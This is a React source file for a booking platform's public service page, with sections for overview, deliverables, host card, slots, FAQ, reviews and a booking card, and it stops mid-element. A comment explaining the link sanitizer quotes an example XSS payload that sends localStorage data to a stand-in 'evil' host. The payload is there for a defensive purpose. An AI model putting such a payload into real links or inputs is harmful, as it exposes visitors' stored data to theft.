/**
 * ServiceDetail — public service page at /:username/:slug
 * Sections: Hero · scrolling sections (Overview, Deliverables, Host, FAQ, Important Notes, Reviews) · Sticky sidebar
 */
import { useState, useEffect, useLayoutEffect, useRef } from 'react';
import { useParams, Link, useNavigate } from 'react-router-dom';
import DOMPurify from 'dompurify';
import { svcGetPublicByProfile, getAvailableSlots } from '../services/api';
import { applyProfileTheme, isValidHex, DEFAULT_THEME_COLOR } from '../utils/themeUtils';
import Seo from '../components/common/Seo';
import PoweredByMeeticulous from '../components/common/PoweredByMeeticulous';
import RenamedHostRedirect from '../components/common/RenamedHostRedirect';
import ErrorPage from './ErrorPage';
import TransientError from '../components/error/TransientError';
import { isNotFoundError } from '../utils/fetchError';
import { useMinimalFooter, useServiceChrome } from '../context/ChromeContext';
import { resolveServiceSeo, serviceGraphJsonLd, serviceSummary, SITE_URL } from '../utils/seo';
import { serviceFaqs } from '../utils/serviceFaqs';
import PetalSpinner from '../components/common/PetalSpinner';
import { prerendered } from '../services/prerenderData';

// Production base for canonical/OG (Vercel env overrides the apex default).
const SEO_SITE = import.meta.env?.VITE_PUBLIC_SITE_URL || SITE_URL;

// Sanitize vendor-supplied rich text before rendering as HTML. Strips <script>,
// event handlers (onerror/onload/…), javascript:/data: URLs, <iframe>, etc.
// SECURITY: long_description is vendor-controlled and shown on a public page —
// rendering it raw is stored XSS against every guest/host who views it.
const sanitizeHtml = (dirty) =>
  DOMPurify.sanitize(String(dirty || ''), { USE_PROFILES: { html: true } });

// ─── Helpers ─────────────────────────────────────────────────────────────────

const fmtDuration = (min) => {
  if (!min) return '—';
  if (min < 60) return `${min} min`;
  const h = Math.floor(min / 60), m = min % 60;
  return m ? `${h}h ${m}m` : `${h}h`;
};

// "14:30" → "2:30 PM". Slots come back from the API as 24h "HH:MM" strings.
const fmt12 = (hhmm) => {
  const [h, m] = String(hhmm).split(':').map(Number);
  if (Number.isNaN(h)) return hhmm;
  const ap = h >= 12 ? 'PM' : 'AM';
  const h12 = ((h + 11) % 12) + 1;
  return `${h12}:${String(m || 0).padStart(2, '0')} ${ap}`;
};

// Friendly label for a date relative to today: Today / Tomorrow / "Wed".
const dayLabel = (d) => {
  const today = new Date(); today.setHours(0, 0, 0, 0);
  const dd = new Date(d); dd.setHours(0, 0, 0, 0);
  const diff = Math.round((dd - today) / 86400000);
  if (diff === 0) return 'Today';
  if (diff === 1) return 'Tomorrow';
  return dd.toLocaleDateString('en-IN', { weekday: 'short' });
};

// "Jun 25" sub-label under the day name.
const shortDate = (d) =>
  new Date(d).toLocaleDateString('en-IN', { month: 'short', day: 'numeric' });

// Map the service type enum to a human label for the hero eyebrow.
const TYPE_LABEL = { '1-on-1': '1:1 Session', group: 'Group Session', paid_dm: 'Priority DM' };

const Stars = ({ avg, count, size = 'sm' }) => {
  const sz = size === 'lg' ? 'w-5 h-5' : 'w-4 h-4';
  return (
    <div className="flex items-center gap-1">
      {[1,2,3,4,5].map(s => (
        <svg key={s} className={`${sz} ${s <= Math.round(avg) ? 'text-amber-400' : 'text-gray-200'}`} fill="currentColor" viewBox="0 0 20 20">
          <path d="M9.049 2.927c.3-.921 1.603-.921 1.902 0l1.07 3.292a1 1 0 00.95.69h3.462c.969 0 1.371 1.24.588 1.81l-2.8 2.034a1 1 0 00-.364 1.118l1.07 3.292c.3.921-.755 1.688-1.54 1.118l-2.8-2.034a1 1 0 00-1.175 0l-2.8 2.034c-.784.57-1.838-.197-1.539-1.118l1.07-3.292a1 1 0 00-.364-1.118L2.98 8.72c-.783-.57-.38-1.81.588-1.81h3.461a1 1 0 00.951-.69l1.07-3.292z"/>
        </svg>
      ))}
      {count > 0 && <span className="text-xs text-gray-500 ml-1">{avg?.toFixed(1)} ({count})</span>}
    </div>
  );
};

// ─── Social icons — outline (linear) set, monochrome ──────────────────────────
const SOCIAL_ICONS = {
  instagram: <><rect x="2" y="2" width="20" height="20" rx="5" ry="5" /><path d="M16 11.37A4 4 0 1 1 12.63 8 4 4 0 0 1 16 11.37z" /><line x1="17.5" y1="6.5" x2="17.51" y2="6.5" /></>,
  youtube: <><path d="M22.54 6.42a2.78 2.78 0 0 0-1.94-2C18.88 4 12 4 12 4s-6.88 0-8.6.46a2.78 2.78 0 0 0-1.94 2A29 29 0 0 0 1 11.75a29 29 0 0 0 .46 5.33A2.78 2.78 0 0 0 3.4 19c1.72.46 8.6.46 8.6.46s6.88 0 8.6-.46a2.78 2.78 0 0 0 1.94-2 29 29 0 0 0 .46-5.25 29 29 0 0 0-.46-5.33z" /><polygon points="9.75 15.02 15.5 11.75 9.75 8.48 9.75 15.02" /></>,
  linkedin: <><path d="M16 8a6 6 0 0 1 6 6v7h-4v-7a2 2 0 0 0-2-2 2 2 0 0 0-2 2v7h-4v-7a6 6 0 0 1 6-6z" /><rect x="2" y="9" width="4" height="12" /><circle cx="4" cy="4" r="2" /></>,
  facebook: <path d="M18 2h-3a5 5 0 0 0-5 5v3H7v4h3v8h4v-8h3l1-4h-4V7a1 1 0 0 1 1-1h3z" />,
  twitter:  <path d="M23 3a10.9 10.9 0 0 1-3.14 1.53 4.48 4.48 0 0 0-7.86 3v1A10.66 10.66 0 0 1 3 4s-4 9 5 13a11.64 11.64 0 0 1-7 2c9 5 20 0 20-11.5a4.5 4.5 0 0 0-.08-.83A7.72 7.72 0 0 0 23 3z" />,
  whatsapp: <path d="M21 11.5a8.38 8.38 0 0 1-.9 3.8 8.5 8.5 0 0 1-7.6 4.7 8.38 8.38 0 0 1-3.8-.9L3 21l1.9-5.7a8.38 8.38 0 0 1-.9-3.8 8.5 8.5 0 0 1 4.7-7.6 8.38 8.38 0 0 1 3.8-.9h.5a8.48 8.48 0 0 1 8 8v.5z" />,
  website: <><circle cx="12" cy="12" r="10" /><line x1="2" y1="12" x2="22" y2="12" /><path d="M12 2a15.3 15.3 0 0 1 4 10 15.3 15.3 0 0 1-4 10 15.3 15.3 0 0 1-4-10 15.3 15.3 0 0 1 4-10z" /></>,
  github: <path d="M9 19c-5 1.5-5-2.5-7-3m14 6v-3.87a3.37 3.37 0 0 0-.94-2.61c3.14-.35 6.44-1.54 6.44-7A5.44 5.44 0 0 0 20 4.77 5.07 5.07 0 0 0 19.91 1S18.73.65 16 2.48a13.38 13.38 0 0 0-7 0C6.27.65 5.09 1 5.09 1A5.07 5.07 0 0 0 5 4.77a5.44 5.44 0 0 0-1.5 3.78c0 5.42 3.3 6.61 6.44 7A3.37 3.37 0 0 0 9 18.13V22" />,
  email: <><path d="M4 4h16c1.1 0 2 .9 2 2v12c0 1.1-.9 2-2 2H4c-1.1 0-2-.9-2-2V6c0-1.1.9-2 2-2z" /><polyline points="22,6 12,13 2,6" /></>,
};
const SOCIAL_ORDER = ['instagram', 'youtube', 'linkedin', 'facebook', 'twitter', 'whatsapp', 'website', 'github', 'email'];

// Sanitize a vendor-supplied social link before using it as an href. social_links
// are vendor-controlled — a value like `javascript:fetch('//evil/?c='+localStorage.user)`
// would be stored XSS against any visitor who clicks it. Allow only http(s) links
// (and mailto: for a valid email); anything else collapses to a harmless '#'.
const EMAIL_RE = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
const safeUrl = (value, isEmail = false) => {
  const v = String(value || '').trim();
  if (isEmail) {
    const addr = v.replace(/^mailto:/i, '');
    return EMAIL_RE.test(addr) ? `mailto:${addr}` : '#';
  }
  return /^https?:\/\//i.test(v) ? v : '#';
};

const SocialIcon = ({ platform, href }) => {
  const icon = SOCIAL_ICONS[platform];
  if (!icon || !href) return null;
  const cleanHref = safeUrl(href, platform === 'email');
  if (cleanHref === '#') return null;
  return (
    <a href={cleanHref} target="_blank" rel="noreferrer"
      className="flex items-center justify-center flex-shrink-0 text-gray-500 border border-gray-200 rounded-lg hover:text-gray-900 hover:border-gray-300 hover:bg-gray-50 transition-colors"
      style={{ width: 34, height: 34 }}
      title={platform.charAt(0).toUpperCase() + platform.slice(1)}>
      <svg className="w-4 h-4" fill="none" stroke="currentColor" strokeWidth={1.8} strokeLinecap="round" strokeLinejoin="round" viewBox="0 0 24 24">
        {icon}
      </svg>
    </a>
  );
};

// Service-meta label for the booking card — "30 Minutes", "1h 30m", etc.
const fmtMetaDuration = (min) => {
  if (!min) return '—';
  if (min < 60) return `${min} Minutes`;
  return fmtDuration(min);
};

// ─── Tab components ───────────────────────────────────────────────────────────

const COLLAPSED_H = 320;

const OverviewTab = ({ html }) => {
  const [expanded, setExpanded] = useState(false);
  const ref = useRef(null);
  const clean = sanitizeHtml(html);
  const [tall, setTall] = useState(false);
  const [fullH, setFullH] = useState(0);

  // Measure full content height so max-height can animate to a real px value
  // (CSS can't transition to `auto`). useLayoutEffect so the collapse is applied
  // BEFORE paint — a plain useEffect measures after paint and snaps the height,
  // which is a visible CLS jump on this prerendered ad-landing page.
  useLayoutEffect(() => {
    const measure = () => {
      if (!ref.current) return;
      const h = ref.current.scrollHeight;
      setFullH(h);
      setTall(h > COLLAPSED_H);
    };
    measure();
    window.addEventListener('resize', measure);
    return () => window.removeEventListener('resize', measure);
  }, [clean]);

  if (!clean) return <p className="text-gray-400 text-sm">No overview provided.</p>;

  return (
    <div className="relative">
      <div
        ref={ref}
        className="prose prose-sm max-w-none text-gray-700 overflow-hidden transition-[max-height] duration-500 ease-in-out"
        style={{ maxHeight: tall ? (expanded ? fullH : COLLAPSED_H) : undefined }}
        dangerouslySetInnerHTML={{ __html: clean }}
      />
      {tall && (
        <div
          className={`pointer-events-none absolute bottom-0 left-0 right-0 h-20 bg-gradient-to-t from-white to-transparent transition-opacity duration-300 ${expanded ? 'opacity-0' : 'opacity-100'}`}
        />
      )}
      {tall && (
        <button onClick={() => setExpanded(e => !e)}
          className="mt-3 text-sm font-medium text-primary hover:underline flex items-center gap-1">
          {expanded ? 'Show Less' : 'Show More'}
          <svg className={`w-4 h-4 transition-transform duration-300 ${expanded ? 'rotate-180' : ''}`} fill="none" stroke="currentColor" viewBox="0 0 24 24">
            <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M19 9l-7 7-7-7"/>
          </svg>
        </button>
      )}
    </div>
  );
};

const DeliverablesTab = ({ included = [], excluded = [] }) => (
  <div className="grid grid-cols-1 sm:grid-cols-2 gap-6">
    <div>
      <h3 className="text-sm font-bold text-gray-800 mb-3 flex items-center gap-2">
        <span className="w-5 h-5 rounded-full bg-green-100 text-green-700 flex items-center justify-center text-xs">✓</span>
        What's Included
      </h3>
      {included.length === 0
        ? <p className="text-xs text-gray-400">Not specified</p>
        : <div className="flex flex-wrap gap-2">
            {included.map((item, i) => (
              <span key={i} className="inline-flex items-center gap-1.5 px-3 py-1.5 rounded-lg bg-green-50 border border-green-200 text-green-800 text-xs font-medium">
                <svg className="w-3 h-3 text-green-600" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2.5} d="M5 13l4 4L19 7"/></svg>
                {item}
              </span>
            ))}
          </div>
      }
    </div>
    <div>
      <h3 className="text-sm font-bold text-gray-800 mb-3 flex items-center gap-2">
        <span className="w-5 h-5 rounded-full bg-red-100 text-red-600 flex items-center justify-center text-xs">✕</span>
        Not Included
      </h3>
      {excluded.length === 0
        ? <p className="text-xs text-gray-400">Not specified</p>
        : <div className="flex flex-wrap gap-2">
            {excluded.map((item, i) => (
              <span key={i} className="inline-flex items-center gap-1.5 px-3 py-1.5 rounded-lg bg-red-50 border border-red-200 text-red-800 text-xs font-medium">
                <svg className="w-3 h-3 text-red-500" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2.5} d="M6 18L18 6M6 6l12 12"/></svg>
                {item}
              </span>
            ))}
          </div>
      }
    </div>
  </div>
);

// Rich host card (service "Host" section). Real signals only — no invented
// response-rate/structured facts. accent = the host's profile theme colour.
const HostTab = ({ vendor, totalServices = 0, totalBookings = 0, rating = 0, reviewCount = 0, onBook }) => {
  if (!vendor?.name) return <p className="text-gray-400 text-sm">No host info.</p>;
  const accent = 'var(--profile-accent, #960D32)';
  const tint = (pct) => `color-mix(in srgb, ${accent} ${pct}%, white)`;
  const expertise = [vendor.profession, vendor.tagline]
    .filter(Boolean).filter((v, i, a) => a.indexOf(v) === i).join(' · ');
  // Years hosting from the join date, when the vendor payload carries it.
  const years = vendor.created_at
    ? Math.max(1, Math.floor((Date.now() - new Date(vendor.created_at).getTime()) / (365.25 * 864e5)))
    : null;
  const stats = [
    rating > 0        && { value: rating.toFixed(1), sub: `(${reviewCount})`, label: reviewCount === 1 ? 'review' : 'reviews', star: true },
    totalBookings > 0 && { value: totalBookings, label: 'booked' },
    totalServices > 0 && { value: totalServices, label: totalServices === 1 ? 'service' : 'services' },
    years            && { value: years, label: years === 1 ? 'yr hosting' : 'yrs hosting' },
  ].filter(Boolean);

  return (
    <div className="rounded-2xl border border-gray-200 bg-white p-5 sm:p-6">
      <div className="flex flex-col sm:flex-row gap-5">
        {/* Avatar + verified seal */}
        <div className="relative w-20 h-20 flex-shrink-0">
          {vendor.profile_image
            ? <img src={vendor.profile_image} alt={[vendor.name, vendor.profession].filter(Boolean).join(', ')} className="w-20 h-20 rounded-2xl object-cover"/>
            : <div className="w-20 h-20 rounded-2xl flex items-center justify-center text-3xl font-bold" style={{ background: tint(12), color: accent }}>{vendor.name.charAt(0).toUpperCase()}</div>}
          {vendor.is_verified && (
            <span className="absolute -bottom-1.5 -right-1.5 w-7 h-7 rounded-full flex items-center justify-center border-[3px] border-white" style={{ background: accent }} aria-label="Verified host">
              <svg className="w-3.5 h-3.5" viewBox="0 0 24 24" fill="none" stroke="#fff" strokeWidth={3} strokeLinecap="round" strokeLinejoin="round"><path d="M20 6 9 17l-5-5"/></svg>
            </span>
          )}
        </div>

        <div className="flex-1 min-w-0">
          <div className="flex items-center gap-2 flex-wrap">
            <h3 className="font-display text-xl font-extrabold tracking-tight text-gray-900">{vendor.name}</h3>
            {vendor.is_verified && (
              <span className="inline-flex items-center rounded-full px-2.5 py-0.5 text-[11px] font-semibold" style={{ background: tint(10), color: accent }}>Verified host</span>
            )}
          </div>
          {expertise && <p className="text-sm font-medium mt-0.5" style={{ color: accent }}>{expertise}</p>}

          {/* Signal strip — real data only */}
          {stats.length > 0 && (
            <div className="flex flex-wrap items-center gap-x-5 gap-y-2 mt-3.5">
              {stats.map((s, i) => (
                <div key={i} className="flex items-baseline gap-1.5">
                  {s.star && <svg className="w-4 h-4 self-center text-amber-400" fill="currentColor" viewBox="0 0 20 20"><path d="M9.049 2.927c.3-.921 1.603-.921 1.902 0l1.07 3.292a1 1 0 00.95.69h3.462c.969 0 1.371 1.24.588 1.81l-2.8 2.034a1 1 0 00-.364 1.118l1.07 3.292c.3.921-.755 1.688-1.54 1.118l-2.8-2.034a1 1 0 00-1.175 0l-2.8 2.034c-.784.57-1.838-.197-1.539-1.118l1.07-3.292a1 1 0 00-.364-1.118L2.98 8.72c-.783-.57-.38-1.81.588-1.81h3.461a1 1 0 00.951-.69l1.07-3.292z"/></svg>}
                  <span className="text-lg font-bold text-gray-900 leading-none">{s.value}</span>
                  {s.sub && <span className="text-xs text-gray-400 leading-none">{s.sub}</span>}
                  <span className="text-xs text-gray-500 leading-none">{s.label}</span>
                </div>
              ))}
            </div>
          )}

          {vendor.bio && <p className="text-sm text-gray-600 mt-4 leading-relaxed line-clamp-4">{vendor.bio}</p>}

          {/* Actions — existing flows only */}
          <div className="flex flex-wrap items-center gap-2.5 mt-5">
            {onBook && (
              <button type="button" onClick={onBook}
                className="inline-flex items-center justify-center rounded-full px-5 h-11 text-sm font-semibold text-white transition-opacity hover:opacity-90 outline-none focus-visible:ring-2 focus-visible:ring-offset-2"
                style={{ background: accent, '--tw-ring-color': accent }}>
                Book a slot
              </button>
            )}
            {vendor.username && (
              <Link to={`/${vendor.username}`}
                className="inline-flex items-center gap-1.5 rounded-full px-5 h-11 text-sm font-semibold transition-colors hover:bg-gray-50 outline-none focus-visible:ring-2 focus-visible:ring-offset-2"
                style={{ color: accent, border: `1.5px solid ${tint(30)}`, '--tw-ring-color': accent }}>
                Visit profile
                <svg className="w-4 h-4" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M10 6H6a2 2 0 00-2 2v10a2 2 0 002 2h10a2 2 0 002-2v-4M14 4h6m0 0v6m0-6L10 14"/></svg>
              </Link>
            )}
          </div>
        </div>
      </div>
    </div>
  );
};

// ─── More from this host — the host's other active services (audit G-3) ────────
// Real rows from the service payload (moreServices); internal links to each page.
const moreLabel = (s) => [
  Number(s.duration) > 0 ? `${Number(s.duration)} min` : null,
  s.meeting_mode === 'offline' ? 'In person' : 'Online',
  s.price_on_request ? 'Price on request' : Number(s.price) > 0 ? `₹${Number(s.price).toLocaleString('en-IN')}` : 'Free',
].filter(Boolean).join(' · ');
const MoreFromHost = ({ vendor, services = [] }) => {
  return (
    <section aria-labelledby="more-from-host" className="mt-5">
      <h3 id="more-from-host" className="font-display text-base font-bold text-ink">More from {vendor.name}</h3>
      <ul className="mt-3 grid gap-2 sm:grid-cols-2">
        {services.map((s) => (
          <li key={s.slug}>
            <Link to={`/${vendor.username}/${s.slug}`} className="mt-card mt-card--blush block p-4 no-underline transition-opacity hover:opacity-90">
              <span className="block text-sm font-semibold text-ink">{s.title}</span>
              <span className="mt-1 block text-xs text-muted">{moreLabel(s)}</span>
            </Link>
          </li>
        ))}
      </ul>
    </section>
  );
};

// ─── Important Notes — host-authored pre-booking notes (blush callout) ─────────
const ImportantNotes = ({ text }) => (
  <div className="mt-card mt-card--blush flex gap-3 p-4">
    <svg className="w-5 h-5 flex-shrink-0 mt-0.5 text-maroon" fill="none" stroke="currentColor" strokeWidth={2} viewBox="0 0 24 24">
      <circle cx="12" cy="12" r="9"/><path strokeLinecap="round" d="M12 16v-4M12 8.5h.01"/>
    </svg>
    <p className="text-sm leading-relaxed whitespace-pre-line text-ink">{text}</p>
  </div>
);

// ─── Available Slots preview — real server slots, next 2 open days × 2 each ────
// Self-contained: fetches only when mounted (i.e. when the Host section renders).
// Scans up to 7 days, stops at 2 with openings.
const AvailableSlotsPreview = ({ hostId, serviceId, onViewAll }) => {
  const [days, setDays] = useState(null); // null = loading · [] = none found

  useEffect(() => {
    let cancelled = false;
    (async () => {
      if (!hostId || !serviceId) { setDays([]); return; }
      const found = [];
      const today = new Date(); today.setHours(0, 0, 0, 0);
      for (let i = 0; i < 7 && found.length < 2; i++) {
        const d = new Date(today); d.setDate(today.getDate() + i);
        const dateStr = `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, '0')}-${String(d.getDate()).padStart(2, '0')}`;
        try {
          const { data } = await getAvailableSlots(hostId, serviceId, dateStr);
          const slots = Array.isArray(data?.slots) ? data.slots : [];
          if (slots.length) found.push({ date: d, slots: slots.slice(0, 2) });
        } catch { /* skip this day, keep scanning */ }
      }
      if (!cancelled) setDays(found);
    })();
    return () => { cancelled = true; };
  }, [hostId, serviceId]);

  return (
    <div className="mt-6 pt-6 border-t border-gray-100">
      <div className="flex items-center justify-between mb-4">
        <h3 className="text-sm font-bold text-gray-900">Available slots</h3>
        <button onClick={onViewAll} className="text-sm font-medium hover:underline"
          style={{ color: "var(--profile-accent, var(--mt-maroon))" }}>
          View all →
        </button>
      </div>
      {days === null ? (
        <div className="flex gap-2">
          {[0, 1].map(i => <div key={i} className="h-14 flex-1 rounded-xl bg-gray-100 animate-pulse"/>)}
        </div>
      ) : days.length === 0 ? (
        <p className="text-sm text-gray-400">No open slots in the next few days — tap “View all” for the full calendar.</p>
      ) : (
        <div className="space-y-3">
          {days.map(({ date, slots }) => (
            <div key={date.toISOString()} className="flex items-center gap-3">
              <div className="w-20 flex-shrink-0">
                <div className="text-sm font-semibold text-gray-900">{dayLabel(date)}</div>
                <div className="text-xs text-gray-400">{shortDate(date)}</div>
              </div>
              <div className="flex flex-wrap gap-2">
                {slots.map(t => (
                  <button key={t} onClick={onViewAll}
                    className="rounded-full border border-gray-200 px-3.5 py-1.5 text-sm font-medium text-gray-700 transition-colors hover:border-maroon hover:bg-blush hover:text-maroon">
                    {fmt12(t)}
                  </button>
                ))}
              </div>
            </div>
          ))}
        </div>
      )}
    </div>
  );
};

const FAQTab = ({ faqs = [] }) => {
  const [open, setOpen] = useState(null);
  if (faqs.length === 0) return <p className="text-gray-400 text-sm">No FAQs provided.</p>;
  return (
    <div className="divide-y divide-gray-100">
      {faqs.map((faq, i) => (
        <div key={i} className="py-4">
          <button onClick={() => setOpen(open === i ? null : i)}
            className="w-full flex items-center justify-between gap-3 text-left">
            <span className="text-sm font-semibold text-gray-800">{faq.question}</span>
            <svg className={`w-5 h-5 flex-shrink-0 text-gray-400 transition-transform ${open === i ? 'rotate-180' : ''}`} fill="none" stroke="currentColor" viewBox="0 0 24 24">
              <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M19 9l-7 7-7-7"/>
            </svg>
          </button>
          {/* Smooth accordion — grid 0fr→1fr animates height with no JS measuring. */}
          <div className={`grid overflow-hidden transition-all duration-300 ease-out ${open === i ? 'mt-3 grid-rows-[1fr] opacity-100' : 'grid-rows-[0fr] opacity-0'}`}>
            <p className="min-h-0 overflow-hidden text-sm text-gray-600 leading-relaxed pr-8">{faq.answer}</p>
          </div>
        </div>
      ))}
    </div>
  );
};

// Maroon review star (brand) — filled or empty. Marigold is reserved for open slots.
const RevStar = ({ filled }) => (
  <svg className="w-3.5 h-3.5" style={{ color: filled ? 'var(--mt-maroon, #960D32)' : '#EBDCD9' }} fill="currentColor" viewBox="0 0 20 20"><path d="M9.049 2.927c.3-.921 1.603-.921 1.902 0l1.07 3.292a1 1 0 00.95.69h3.462c.969 0 1.371 1.24.588 1.81l-2.8 2.034a1 1 0 00-.364 1.118l1.07 3.292c.3.921-.755 1.688-1.54 1.118l-2.8-2.034a1 1 0 00-1.175 0l-2.8 2.034c-.784.57-1.838-.197-1.539-1.118l1.07-3.292a1 1 0 00-.364-1.118L2.98 8.72c-.783-.57-.38-1.81.588-1.81h3.461a1 1 0 00.951-.69l1.07-3.292z"/></svg>
);

const ReviewsTab = ({ reviews = [], avgRating, ratingBreakdown = [] }) => {
  const total = reviews.length;
  const avg = avgRating || 0;
  // Always show the summary — fall back to an empty 5→1 breakdown when no reviews
  const breakdown = ratingBreakdown.length
    ? ratingBreakdown
    : [5, 4, 3, 2, 1].map(star => ({ star, count: 0 }));
  // % recommend = share of 4- and 5-star ratings
  const positive = breakdown.filter(b => b.star >= 4).reduce((s, b) => s + (b.count || 0), 0);
  const recommendPct = total ? Math.round((positive / total) * 100) : 0;
  // Promote the first review that has a comment into a featured pull-quote.
  const featured = reviews.find(r => r.comment) || null;
  const rest = featured ? reviews.filter(r => r !== featured) : reviews;
  const fmtDate = (d) => new Date(d).toLocaleDateString('en-IN', { day: 'numeric', month: 'short', year: 'numeric' });

  return (
    <div>
      {/* Summary — score + per-star bars on a blush panel */}
      <div className="flex flex-col sm:flex-row items-stretch gap-5 rounded-2xl p-5 mb-4 bg-blush">
        <div className="flex flex-shrink-0 flex-col items-center justify-center text-center sm:border-r sm:pr-6"
          style={{ borderColor: "color-mix(in srgb, var(--mt-maroon) 16%, transparent)" }}>
          <div className="text-5xl font-black leading-none text-maroon">{avg.toFixed(1)}<span className="text-xl font-bold text-gray-400">/5</span></div>
          <div className="mt-2 flex gap-0.5">{[1,2,3,4,5].map(s => <RevStar key={s} filled={s <= Math.round(avg)} />)}</div>
          <p className="mt-1.5 text-xs text-gray-500">{total} review{total === 1 ? '' : 's'}</p>
        </div>
        <div className="flex flex-1 flex-col justify-center gap-1.5">
          {breakdown.map(({ star, count }) => {
            const pct = total ? Math.round((count / total) * 100) : 0;
            return (
              <div key={star} className="flex items-center gap-2">
                <span className="w-3 text-right text-xs font-medium text-gray-500">{star}</span>
                <RevStar filled />
                <div className="h-2 flex-1 overflow-hidden rounded-full bg-white">
                  <div className="h-full rounded-full transition-all" style={{ width: `${pct}%`, background: "var(--mt-maroon)" }}/>
                </div>
                <span className="w-9 text-right text-xs text-gray-500">{pct}%</span>
              </div>
            );
          })}
        </div>
      </div>

      {total === 0 ? (
        <p className="text-gray-400 text-sm">No reviews yet.</p>
      ) : (
        <>
          {recommendPct >= 1 && (
            <div className="inline-flex items-center gap-2 mb-4 rounded-full px-3.5 py-2 text-sm font-semibold"
              style={{ background: 'var(--green-100, #E3F4EA)', color: 'var(--green-600, #1F7A4D)' }}>
              <svg className="w-4 h-4" fill="none" stroke="currentColor" strokeWidth={2} viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" d="M14 9V5a3 3 0 00-3-3l-4 9v11h11.28a2 2 0 002-1.7l1.38-9a2 2 0 00-2-2.3zM7 22H4a2 2 0 01-2-2v-7a2 2 0 012-2h3"/></svg>
              {recommendPct}% of guests recommend this session
            </div>
          )}

          {featured && (
            <figure className="relative overflow-hidden rounded-2xl p-6 mb-4 bg-blush">
              <span aria-hidden className="pointer-events-none absolute -top-2 left-4 font-serif italic text-maroon/20" style={{ fontSize: 110, lineHeight: 1 }}>“</span>
              <blockquote className="relative font-serif italic text-ink leading-snug mb-4" style={{ fontSize: 'clamp(18px, 4vw, 22px)', maxWidth: '46ch' }}>
                {featured.comment}
              </blockquote>
              <figcaption className="flex items-center flex-wrap gap-x-3 gap-y-2">
                <span className="flex h-11 w-11 flex-shrink-0 items-center justify-center rounded-full font-bold text-white" style={{ background: "var(--mt-maroon)" }}>
                  {featured.profiles?.name?.charAt(0) || '?'}
                </span>
                <span>
                  <span className="block text-sm font-semibold text-gray-900">
                    {featured.profiles?.name || 'Guest'}
                    {featured.booking_id && (
                      <span className="ml-2 inline-flex items-center gap-1 rounded-full px-2 py-0.5 text-[11px] font-semibold align-middle" style={{ background: 'var(--green-100, #E3F4EA)', color: 'var(--green-600, #1F7A4D)' }}>
                        <svg className="w-2.5 h-2.5" fill="none" stroke="currentColor" strokeWidth={2.6} viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" d="M5 13l4 4L19 7"/></svg>
                        Verified booking
                      </span>
                    )}
                  </span>
                  <span className="block text-xs text-gray-400">{fmtDate(featured.created_at)}</span>
                </span>
                <span className="ml-auto flex gap-0.5">{[1,2,3,4,5].map(s => <RevStar key={s} filled={s <= Math.round(featured.rating)} />)}</span>
              </figcaption>
            </figure>
          )}

          {rest.length > 0 && (
            <div className="grid grid-cols-1 sm:grid-cols-2 gap-4">
              {rest.map(r => (
                <div key={r.id} className="flex flex-col rounded-2xl border border-gray-100 bg-white p-5">
                  <div className="mb-3 flex gap-0.5">{[1,2,3,4,5].map(s => <RevStar key={s} filled={s <= Math.round(r.rating)} />)}</div>
                  {r.comment && <p className="flex-1 text-sm leading-relaxed text-gray-700">“{r.comment}”</p>}
                  <div className="mt-4 flex items-center gap-2.5 border-t border-gray-50 pt-3">
                    <div className="flex h-8 w-8 flex-shrink-0 items-center justify-center rounded-full text-xs font-bold bg-blush text-maroon">
                      {r.profiles?.name?.charAt(0) || '?'}
                    </div>
                    <div className="min-w-0">
                      <div className="truncate text-sm font-semibold text-gray-900">{r.profiles?.name || 'Anonymous'}</div>
                      <div className="text-xs text-gray-400">{fmtDate(r.created_at)}</div>
                    </div>
                  </div>
                </div>
              ))}
            </div>
          )}
        </>
      )}
    </div>
  );
};

// ─── Booking Card (sticky sidebar on desktop, block on mobile) ────────────────

// Conversion-focused trust signals shown under the CTA.
const TRUST_SIGNALS = [
  { key: 'verified',  label: 'Verified host',
    path: 'M9 12l2 2 4-4m6 2a9 9 0 11-18 0 9 9 0 0118 0z' },
  { key: 'instant',   label: 'Instant confirmation',
    path: 'M13 10V3L4 14h7v7l9-11h-7z' },
];

const BookingCard = ({ service, onBookNow, bookingFee = 0, bookingFeeBreakdown = { platformFee: 0, tax: 0 }, compact = false, motionOK = true }) => {
  const priceOnRequest = service.price_on_request === true;
  const isFree = service.price === 0;
  const [feeTipOpen, setFeeTipOpen] = useState(false);

  const imgWrapRef = useRef(null);
  const [imgH, setImgH] = useState(0);
  // useLayoutEffect: reserve the image height before paint to avoid a CLS jump.
  useLayoutEffect(() => {
    if (imgWrapRef.current) setImgH(imgWrapRef.current.scrollHeight);
  }, [service.thumbnail_url]);

  const { platformFee = 0, tax = 0 } = bookingFeeBreakdown || {};
  const total = service.price + bookingFee;

  return (
    <div className="bg-white border border-gray-200 rounded-2xl shadow-sm overflow-hidden">
      {/* Thumbnail — collapses on scroll past hero */}
      <div
        ref={imgWrapRef}
        aria-hidden={compact}
        className="overflow-hidden"
        style={{
          maxHeight: compact ? 0 : (imgH || 240),
          opacity: compact ? 0 : 1,
          transform: compact ? 'translateY(-10px) scale(0.97)' : 'none',
          transition: motionOK
            ? 'max-height 460ms cubic-bezier(0.22,1,0.36,1), opacity 300ms ease, transform 460ms cubic-bezier(0.22,1,0.36,1)'
            : 'none',
        }}
      >
        <img src={service.thumbnail_url || '/service-og-default.jpg'} alt={service.title}
             className="w-full aspect-[16/10] object-cover"/>
      </div>
      <div className="p-5">
        {/* Pricing — service price + platform fee & tax breakdown */}
        <div className="mb-1">
          {priceOnRequest ? (
            <div className="text-2xl font-black text-gray-900 leading-none">Price on request</div>
          ) : isFree ? (
            <div className="text-3xl font-black text-gray-900 leading-none">Free</div>
          ) : (
            <>
              <div className="flex items-baseline gap-2">
                <span className="text-3xl font-black text-gray-900 leading-none">₹{service.price}</span>
              </div>
              {platformFee > 0 && (
                <p className="relative mt-1.5 flex items-center gap-1 text-xs text-gray-500">
                  <span>+ ₹{bookingFee} Platform Fee (incl. GST)</span>
                  <button type="button" onClick={() => setFeeTipOpen(o => !o)} aria-label="View fee breakdown"
